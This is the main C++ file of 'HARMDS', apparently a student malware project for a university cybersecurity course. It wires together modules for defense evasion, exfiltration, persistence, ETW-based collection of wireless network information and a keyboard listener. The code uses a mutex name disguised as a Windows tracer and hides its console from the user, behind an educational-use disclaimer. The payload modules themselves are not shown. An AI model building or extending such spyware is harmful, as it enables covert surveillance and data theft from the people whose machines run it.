#include <Windows.h>
#include <thread>
#include <iostream>
#include "./defenseEvasion/evasion.h"
#include "./exfiltration/exfil.h"
#include "./persistence/persist.h"
#include "./etw/session.h"
#include "./keyboardListenerMabobberMadoodle/qwerty.h"

BOOL disclaimer() {
	int alert = MessageBox(NULL, L"This project was developed for the CYBER 344 BYU course and it is for educational use only. This project is not intended to be used for malicious purposes and the creators assumer no responsibilities for any damages or incidents that occur. By clicking 'yes' you agree with this statement and allow the program to run on this device. If 'no' is selected the program will terminate.", L"DISCLAIMER", MB_YESNO | MB_ICONWARNING | MB_TOPMOST);
	if (alert == IDNO) {
		MessageBox(NULL, L"Understood. The request will be honored.", L"HARMDS TERMINATE", MB_OK);
		return FALSE;
	}
	return TRUE;
}

int main() {
	// Sets a mutex so only one instance of HARMDS can run on a system
	HANDLE hMutex = CreateMutexW(NULL, FALSE, L"Global\\LANMAN_ETW_Tracer");
	DWORD mutexError = GetLastError();

	if (hMutex == NULL) {
		return 1;
	}
	if (GetLastError() == ERROR_ALREADY_EXISTS) {
		CloseHandle(hMutex);
		return 0;
	}

	// Backgrounds the terminal screen so it is less visible to a user
	FreeConsole(); 

	// Shows disclaimer and user chooses to agree or not
	BOOL result = 0;
	std::thread disclaim([&result]{ result = disclaimer(); });
	disclaim.join();
	if (result == FALSE) {
		return 0;
	}

	// Startup sequence

	// Sets EventViewer's config

	// Waits till event viewer is full

	// ETW time - grabs information about connected wireless networks
	std::thread etwThread;
	etwThread = std::thread(StartEtwSession);

	// text. ToDo: Figure out the order of events

	// Shutdown sequence
	if (etwThread.joinable()) { etwThread.join(); } // Add one of these for each thread you make if you do not call join before the shutdown sequence.
	StopEtwSession();
	CloseHandle(hMutex);
	return 0;
}